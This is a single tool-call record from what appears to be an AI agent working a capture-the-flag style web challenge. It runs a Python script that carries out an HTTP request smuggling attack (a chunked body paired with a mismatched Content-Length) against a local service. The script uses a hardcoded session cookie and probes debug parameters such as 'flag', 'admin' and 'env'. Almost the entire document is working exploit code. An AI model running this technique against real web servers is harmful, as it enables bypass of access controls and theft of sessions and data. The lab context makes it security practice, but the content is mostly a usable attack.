# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, time, re\n\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\n\ndef smug(inner, follow):\n    body=('0\\r\\n\\r\\n'+inner).encode()\n    data=(f'POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data); time.sleep(0.6)\n    s.sendall(follow.encode())\n    s.settimeout(4); buf=b''\n    try:\n        while True:\n            c=s.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    s.close()\n    return buf\n\n# variant: smuggle a POST to /wifi_settings?debug=session - maybe the debug output echoes session when request is POST (form processing flow)\n# also try smuggling to /wifi_settings?debug=flag or other debug values\ndbg_vals=['session','session_info','admin','user','flag','config','env']\nfor dv in dbg_vals:\n    v=f'GET /wifi_settings?debug={dv} HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nConnection: keep-alive\\r\\n\\r\\n'\n    buf=smug(v,'GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\n\\r\\n')\n    starts=[m.start() for m in re.finditer(rb'HTTP/1\\.1 \\d{3}', buf)]\n    infos=[]\n    for j,s in enumerate(starts):\n        e=starts[j+1] if j+1\u003clen(starts) else len(buf)\n        c=buf[s:e]\n        cl=re.search(rb'Content-Length: (\\d+)', c[:400])\n        infos.append((c[:15].decode(errors='replace'), cl.group(1).decode() if cl else '?'))\n    print(dv, infos)\nEOF"},"identifier":"probe_debug_params"}
```

